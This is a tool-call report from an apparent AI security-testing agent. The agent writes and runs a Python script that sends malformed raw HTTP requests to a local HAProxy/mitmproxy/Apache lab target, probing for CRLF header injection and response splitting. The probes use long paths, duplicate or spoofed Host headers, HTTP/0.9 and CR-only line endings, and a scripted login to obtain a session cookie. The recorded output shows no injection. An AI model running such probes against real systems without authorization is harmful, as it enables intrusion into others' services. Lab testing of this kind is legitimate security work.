# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-7
- **Identifier**: haproxy_error_page_crlf_probe
- **Call ID**: 3JFwAUDgdliktlxGLHxgLsf9fh3

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    cat > /tmp/haproxy_cve_test.py << 'PYEOF'
    import socket, re, time

    TARGET = ("127.0.0.1", 32852)

    def send_raw(req_bytes, timeout=5):
        try:
            s = socket.create_connection(TARGET, timeout=3)
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            s.sendall(req_bytes)
            s.settimeout(timeout)
            data = b""
            try:
                while True:
                    c = s.recv(8192)
                    if not c: break
                    data += c
            except: pass
            s.close()
            return data.decode("latin-1", errors="replace")
        except Exception as e:
            return f"ERROR: {e}"

    def check_hrs(resp, label):
        if not resp or resp.startswith("ERROR"):
            print(f"[{label}] {resp[:100]}")
            return False
        lines = resp.split("\r\n")
        status = lines[0] if lines else "?"
        # Look for user-controllable content in response headers
        hdrs = []
        for l in lines[1:]:
            if l == "": break
            hdrs.append(l)
        # Check for injected CRLF artifacts
        has_inject = "X-Injected" in resp or "HRS_PROOF" in resp
        # Check for HAProxy-specific headers
        haproxy_hdrs = [h for h in hdrs if "haproxy" in h.lower() or "server" in h.lower()]
        # Check for any response header containing user input markers
        marker_hits = [h for h in hdrs if any(m in h for m in ["TESTMARKER", "LONGPATH", "INJECT", "FLAG", "flag"])]
        print(f"[{label}] {status} | HAProxyHdrs={haproxy_hdrs[:2]} | Markers={marker_hits[:2]} | Injected={has_inject}")
        if len(resp) > 500:
            # Print first 500 chars of body
            body_idx = resp.find("\r\n\r\n")
            if body_idx > 0:
                body = resp[body_idx+4:body_idx+400]
                # Check for user input in body
                for marker in ["TESTMARKER", "LONGPATH", "INJECT"]:
                    if marker in body:
                        print(f"  [!!!] {marker} found in body!")
        return has_inject

    print("=== HAProxy Error Page / Response Layer Probes ===\n")

    # Test 1: Very long URL (might trigger HAProxy buffer overflow or error reflection)
    long_path = "/" + "A" * 4000
    resp = send_raw(f"GET {long_path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n".encode())
    check_hrs(resp, "long_4000")

    # Test 2: URL with TESTMARKER (check if path reflected in error page)
    resp = send_raw(b"GET /TESTMARKER_PATH_HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n")
    check_hrs(resp, "marker_path")

    # Test 3: HTTP/1.0 request (older protocol, might bypass mitmproxy strictness)
    resp = send_raw(b"GET /TESTMARKER10 HTTP/1.0\r\n\r\n")
    check_hrs(resp, "http10")

    # Test 4: Connection: close with very short read (might trigger 502 from HAProxy)
    resp = send_raw(b"GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n")
    check_hrs(resp, "baseline_close")

    # Test 5: Invalid/overly long header value
    long_hdr = "X-Custom: " + "TESTMARKER" * 500
    resp = send_raw(f"GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n{long_hdr}\r\nConnection: close\r\n\r\n".encode())
    check_hrs(resp, "long_header")

    # Test 6: Multiple Host headers (HAProxy might use one for error page)
    resp = send_raw(b"GET /TESTMARKER_MULTI HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nHost: internal.router\r\nConnection: close\r\n\r\n")
    check_hrs(resp, "multi_host")

    # Test 7: Try triggering 502 by sending request to non-existent backend via Host manipulation
    # If HAProxy routes by Host, unknown Host might trigger HAProxy's own 502/404
    resp = send_raw(b"GET /INJECT_TEST HTTP/1.1\r\nHost: unknown.invalid\r\nConnection: close\r\n\r\n")
    check_hrs(resp, "unknown_host")

    # Test 8: HTTP/0.9 (no headers, just GET)
    resp = send_raw(b"GET /TESTMARKER_HTTP09\r\n")
    check_hrs(resp, "http09")

    # Test 9: CR-only line endings (HAProxy might interpret differently)
    resp = send_raw(b"GET /INJECT_CR HTTP/1.1\rHost: 127.0.0.1:32852\rConnection: close\r\r")
    check_hrs(resp, "cr_only")

    # Test 10: Check if POST /wifi_settings response from HAProxy contains internal proxy headers
    # that might be injectable
    login_body = b"username=test&password=test"
    login_req = f"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(login_body)}\r\nConnection: close\r\n\r\n".encode() + login_body
    s = socket.create_connection(TARGET, timeout=5)
    s.sendall(login_req)
    s.settimeout(4)
    login_resp = b""
    try:
        while True:
            c = s.recv(4096)
            if not c: break
            login_resp += c
    except: pass
    s.close()
    login_text = login_resp.decode("latin-1")
    m = re.search(r"Set-Cookie:\s*(session=[^;]+)", login_text)
    cookie = m.group(1) if m else ""
    print(f"\n[login] cookie={cookie[:40]}...")

    # Test 11: POST /wifi_settings - examine FULL response headers for proxy artifacts
    wifi_body = b"ssid=TEST&security=None"
    wifi_req = f"POST /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(wifi_body)}\r\nConnection: close\r\n\r\n".encode() + wifi_body
    resp = send_raw(wifi_req, timeout=8)
    check_hrs(resp, "wifi_settings_resp")
    # Print ALL response headers for wifi_settings
    lines = resp.split("\r\n")
    print("  Headers:")
    for l in lines[1:20]:
        if l == "": break
        print(f"    {l}")

    # Test 12: Same POST /wifi_settings but with X-Forwarded-Host or special Host
    wifi_req2 = f"POST /wifi_settings HTTP/1.1\r\nHost: internal.router\r\nX-Forwarded-Host: internal.router\r\nCookie: {cookie}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(wifi_body)}\r\nConnection: close\r\n\r\n".encode() + wifi_body
    resp2 = send_raw(wifi_req2, timeout=8)
    check_hrs(resp2, "wifi_internal_host")

    # Test 13: Check for response header splitting via HAProxy's Location redirect
    # GET / with auth cookie → 302 Location: /login. If we inject into path before redirect...
    resp3 = send_raw(f"GET /TESTMARKER_REDIRECT HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode())
    check_hrs(resp3, "auth_404_marker")

    print("\n=== Done ===")
    PYEOF
    python3 /tmp/haproxy_cve_test.py
shell: ""
timeout: 25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 25 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_3889450831.sh
[info] Stdout(stream):
=== HAProxy Error Page / Response Layer Probes ===

[long_4000] HTTP/1.1 404 NOT FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[marker_path] HTTP/1.1 400 Bad Request | HAProxyHdrs=['Server: mitmproxy 6.0.2'] | Markers=[] | Injected=False
[http10] HTTP/1.1 404 NOT FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[baseline_close] HTTP/1.1 302 FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[long_header] HTTP/1.1 302 FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[multi_host] HTTP/1.1 404 NOT FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[unknown_host] HTTP/1.1 404 NOT FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[http09] HTTP/1.1 400 Bad Request | HAProxyHdrs=['Server: mitmproxy 6.0.2'] | Markers=[] | Injected=False
[cr_only] 

[login] cookie=session=fAhe32-QQfPktwXTuXcCvGNCvaP_e24_...
[wifi_settings_resp] HTTP/1.1 200 OK | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
  Headers:
    Date: Fri, 04 Dec 2026 03:26:26 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 7764
    Cache-Control: public, max-age=0
    Pragma: no-cache
    Expires: 0
    Vary: Cookie,Accept-Encoding
    Set-Cookie: session=fAhe32-QQfPktwXTuXcCvGNCvaP_e24_KZcF_oUTz3k; Expires=Wed, 14 Oct 2026 03:26:26 GMT; HttpOnly; Path=/
    Connection: close
    Content-Type: text/html; charset=utf-8
[wifi_internal_host] HTTP/1.1 200 OK | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False
[auth_404_marker] HTTP/1.1 404 NOT FOUND | HAProxyHdrs=['Server: Apache/2.4.67 (Debian)'] | Markers=[] | Injected=False

=== Done ===

[info] Execution completed in 5s
``````````

## STDERR

(empty)
